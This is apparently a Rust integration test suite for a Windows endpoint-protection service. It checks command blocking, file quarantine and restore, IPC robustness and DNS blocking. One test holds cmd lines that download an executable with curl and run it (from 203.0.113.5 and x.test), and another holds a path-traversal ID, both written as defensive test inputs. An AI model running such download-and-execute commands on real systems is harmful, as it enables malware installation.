//! Runs the real service in a temporary folder on Windows. It judges only programs this test starts, never changes a
//! setting, and uses a harmless file whose fingerprint is on a list made here. Watching programs needs an administrator
//! to see every one of them, but works without.
#![cfg(windows)]

use haltward_ipc::{CALLER_RIGHTS, Client, Event, GuardState, Outcome, Request, Response, Switch, socket_for};
use std::fs::{self, File};
use std::io::{Read, Write};
use std::os::windows::fs::OpenOptionsExt;
use std::os::windows::process::CommandExt;
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::sync::mpsc::{Receiver, channel};
use std::sync::{Mutex, MutexGuard, PoisonError};
use std::time::{Duration, Instant};

/// Each service judges everything this process starts, so tests take turns.
static TURN: Mutex<()> = Mutex::new(());
const BAD: &str = "harmless, but listed later";
/// The SHA-256 of `BAD`.
const FINGERPRINT: &str = "ca69a65dd3f6c030ed067ec15960fa8fa905768b6266d431b7ba7e2eba5e4f18";
const SECRET: [u8; 32] = [7; 32];

struct Service {
    child: Child,
    inbox: PathBuf,
    options: Vec<String>,
    dir: tempfile::TempDir,
    _turn: MutexGuard<'static, ()>,
}

impl Service {
    fn start(more: &[&str]) -> Self {
        let turn = TURN.lock().unwrap_or_else(PoisonError::into_inner);
        let dir = tempfile::Builder::new().prefix("hw test ").tempdir().unwrap();
        let inbox = dir.path().join("inbox");
        fs::create_dir(&inbox).unwrap();
        let pack = haltward_pack::Pack {
            number: 1,
            fingerprints: FINGERPRINT.into(),
            sites: "evil.test".into(),
            ..Default::default()
        };
        fs::write(dir.path().join("pack"), haltward_pack::seal(&pack, &SECRET).unwrap()).unwrap();
        let key: String = haltward_pack::public_key(&SECRET).iter().map(|b| format!("{b:02x}")).collect();
        let place = |name: &str| dir.path().join(name).to_string_lossy().into_owned();
        let mut options: Vec<String> = ["--data", &place("data"), "--only-under", &std::process::id().to_string()]
            .iter()
            .chain(&["--watch", &place("inbox"), "--pack", &place("pack"), "--pack-key", &key])
            .chain(more)
            .map(ToString::to_string)
            .collect();
        for option in &mut options {
            *option = option.replace("{dir}", &dir.path().to_string_lossy());
        }
        let mut service = Self { child: launch(&[], &options), inbox, options, dir, _turn: turn };
        service.wait();
        service
    }
    fn restart(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
        self.child = launch(&[], &self.options);
        self.wait();
    }
    fn wait(&mut self) {
        eventually("the service did not start", 10, || {
            let status = Client::connect(&self.socket()).and_then(|mut c| c.ask(&Request::Status));
            matches!(status, Ok(Response::Status(s)) if s.guards.iter().all(|g| g.state != GuardState::Failed))
        });
    }
    fn socket(&self) -> PathBuf {
        socket_for(&self.dir.path().join("data"))
    }
    fn ask(&self, request: &Request) -> Response {
        Client::connect(&self.socket()).unwrap().ask(request).unwrap()
    }
    fn events(&self) -> Receiver<Event> {
        let (sender, receiver) = channel();
        let client = Client::connect(&self.socket()).unwrap();
        std::thread::spawn(move || client.watch(|event| drop(sender.send(event))));
        std::thread::sleep(Duration::from_millis(300));
        receiver
    }
}
impl Drop for Service {
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}
fn launch(role: &[&str], options: &[String]) -> Child {
    Command::new(env!("CARGO_BIN_EXE_haltwardd")).args(role).args(options).spawn().unwrap()
}
/// `cmd` reads its line itself, so it must arrive exactly like this.
fn shell(line: &str) -> Child {
    Command::new("cmd")
        .raw_arg(format!("/d /c \"{line}\""))
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .unwrap()
}
#[track_caller]
fn eventually(what: &str, seconds: u64, check: impl Fn() -> bool) {
    let started = Instant::now();
    while !check() {
        assert!(started.elapsed() < Duration::from_secs(seconds), "{what}");
        std::thread::sleep(Duration::from_millis(20));
    }
}
#[track_caller]
fn next(events: &Receiver<Event>) -> Event {
    events.recv_timeout(Duration::from_secs(5)).expect("no event arrived")
}

#[test]
fn dangerous_commands_end_and_ordinary_ones_carry_on() {
    let service = Service::start(&[]);
    let events = service.events();
    let mut ordinary = shell("ping -n 30 127.0.0.1");
    // Harmless: it waits, then leaves before the part that looks like an attack.
    let started = Instant::now();
    let mut attack =
        shell("ping -n 30 127.0.0.1 & exit & set TOKEN=S3cret& curl -o x.exe http://203.0.113.5/x & x.exe");
    let event = next(&events);
    println!("stopped after {} ms", started.elapsed().as_millis());
    assert_eq!((event.outcome, event.title.as_str()), (Outcome::Stopped, "We stopped a dangerous command"));
    assert!(!event.subject.contains("S3cret"), "{event:?}");
    attack.wait().unwrap();
    assert!(started.elapsed() < Duration::from_secs(5), "the dangerous command ended by itself");

    let mut unsure = shell("ping -n 30 127.0.0.1 & exit & curl -o x.exe https://x.test/x & x.exe");
    assert_eq!(next(&events).outcome, Outcome::Noticed);
    assert!(unsure.try_wait().unwrap().is_none(), "an uncertain command must not be stopped");
    assert!(ordinary.try_wait().unwrap().is_none(), "an ordinary command was stopped");
    for child in [&mut ordinary, &mut unsure] {
        let _ = Command::new("taskkill").args(["/f", "/t", "/pid", &child.id().to_string()]).output();
        let _ = child.wait();
    }
    let Response::History(history) = service.ask(&Request::History { limit: 10 }) else { panic!() };
    assert_eq!(history.len(), 2, "{history:?}");
}

#[test]
fn a_dangerous_file_is_held_restored_and_deleted() {
    let mut service = Service::start(&[]);
    let events = service.events();
    let file = service.inbox.join("invoice.txt");
    fs::write(service.inbox.join("fine.txt"), "hello").unwrap();
    fs::write(&file, BAD).unwrap();
    let event = next(&events);
    assert_eq!(event.outcome, Outcome::Quarantined, "{event:?}");
    assert!(!file.exists() && service.inbox.join("fine.txt").exists());

    let Response::Quarantine(held) = service.ask(&Request::Quarantine) else { panic!() };
    assert_eq!(held.len(), 1);
    let answer = service.ask(&Request::Restore { id: held[0].id.clone() });
    assert!(matches!(answer, Response::Done(_)), "{answer:?}");
    std::thread::sleep(Duration::from_secs(2));
    assert_eq!(fs::read_to_string(&file).unwrap(), BAD, "a restored file must stay restored");

    // Passed once, then changed to something of the same size with its old date. Still read again.
    let quiet = service.inbox.join("quiet.txt");
    fs::write(&quiet, BAD.replace('h', "x")).unwrap();
    std::thread::sleep(Duration::from_secs(2));
    assert!(quiet.exists());
    let date = fs::metadata(&quiet).unwrap().modified().unwrap();
    let mut change = File::options().write(true).open(&quiet).unwrap();
    change.write_all(BAD.as_bytes()).unwrap();
    change.set_modified(date).unwrap();
    drop(change);
    eventually("the changed file was not caught", 5, || !quiet.exists());

    // The choice survives a restart. A new copy elsewhere, dropped while the service was off, is still caught.
    let copy = service.inbox.join("copy.txt");
    let _ = service.child.kill();
    let _ = service.child.wait();
    fs::write(&copy, BAD).unwrap();
    service.restart();
    eventually("the copy was not caught", 5, || !copy.exists());
    assert!(file.exists());
    assert!(matches!(service.ask(&Request::Delete { id: r"..\..".into() }), Response::Error(_)));

    // Off means off, and it catches up later.
    service.ask(&Request::Switch { guard: Switch::Files, on: false });
    fs::write(&copy, BAD).unwrap();
    std::thread::sleep(Duration::from_secs(2));
    assert!(copy.exists());
    service.ask(&Request::Switch { guard: Switch::Files, on: true });
    eventually("the file was not caught later", 5, || !copy.exists());
}

#[test]
fn broken_clients_do_not_stall_the_service() {
    let service = Service::start(&[]);
    let open = || File::options().access_mode(CALLER_RIGHTS).open(service.socket());
    let connect = || {
        let started = Instant::now();
        loop {
            match open() {
                Err(error) if started.elapsed() > Duration::from_secs(5) => panic!("{error}"),
                Err(_) => std::thread::sleep(Duration::from_millis(5)),
                Ok(pipe) => return pipe,
            }
        }
    };
    let mut idle: Vec<File> = (0..40).map(|_| connect()).collect();
    for pipe in &mut idle {
        let mut answer = String::new();
        if pipe.write_all(b"not json\n").is_ok() {
            let _ = pipe.read_to_string(&mut answer);
        }
        assert!(answer.is_empty() || answer.contains("not understood"), "{answer}");
    }
    let mut endless = connect();
    std::thread::spawn(move || endless.write_all(&vec![b'a'; 1_000_000]));
    // Connects and leaves again before anyone answers.
    (0..20).for_each(|_| drop(connect()));
    assert!(matches!(service.ask(&Request::Status), Response::Status(_)));
    // An ordinary caller cannot open a second entrance under the same name and answer in the guard's place.
    assert!(File::options().access_mode(CALLER_RIGHTS | 0x4).open(service.socket()).is_err() || is_administrator());
}

fn is_administrator() -> bool {
    Command::new("net").arg("session").output().is_ok_and(|output| output.status.success())
}

fn look_up(server: std::net::SocketAddr, site: &str) -> Option<u8> {
    let socket = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
    socket.set_read_timeout(Some(Duration::from_secs(3))).unwrap();
    let mut query = vec![1, 2, 1, 0, 0, 1, 0, 0, 0, 0, 0, 0];
    for label in site.split('.') {
        query.push(u8::try_from(label.len()).unwrap());
        query.extend(label.bytes());
    }
    query.extend([0, 0, 1, 0, 1]);
    socket.send_to(&query, server).unwrap();
    let mut buffer = [0; 2048];
    socket.recv(&mut buffer).ok().map(|_| buffer[3] & 0x0F)
}

/// Answers every lookup with "no error".
fn upstream() -> std::net::SocketAddr {
    let socket = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
    let address = socket.local_addr().unwrap();
    std::thread::spawn(move || {
        let mut buffer = [0; 2048];
        loop {
            let Ok((size, client)) = socket.recv_from(&mut buffer) else { continue };
            buffer[2] |= 0x80;
            let _ = socket.send_to(&buffer[..size], client);
        }
    });
    address
}

#[test]
fn bad_websites_are_blocked_and_a_crash_never_leaves_anyone_offline() {
    let listen = std::net::UdpSocket::bind("127.0.0.1:0").unwrap().local_addr().unwrap();
    let shared = tempfile::tempdir().unwrap();
    let network = shared.path().join("network");
    fs::write(&network, format!("{{\"manual\":[],\"automatic\":[\"{}\"]}}", upstream())).unwrap();
    let taken = |path: &Path| fs::read_to_string(path).unwrap_or_default().contains("[\"127.0.0.1\"]");

    let mut service =
        Service::start(&["--pretend-network", network.to_str().unwrap(), "--listen", &listen.to_string()]);
    eventually("the settings were not taken over", 10, || taken(&network));
    let mut watchdog = launch(&["watchdog"], &service.options);
    assert_eq!(look_up(listen, "fine.test"), Some(0));
    assert_eq!(look_up(listen, "login.evil.test"), Some(3));
    let _ = service.child.kill();
    let _ = service.child.wait();
    let died = Instant::now();
    eventually("the watchdog did not restore the settings", 10, || !taken(&network));
    println!("restored after {} ms", died.elapsed().as_millis());
    service.restart();
    eventually("the settings were not taken over again", 10, || taken(&network));
    let _ = watchdog.kill();
    let _ = watchdog.wait();
    let _ = service.child.kill();
    let _ = service.child.wait();
    assert!(launch(&["restore-dns"], &service.options).wait().unwrap().success());
    assert!(!taken(&network));
}
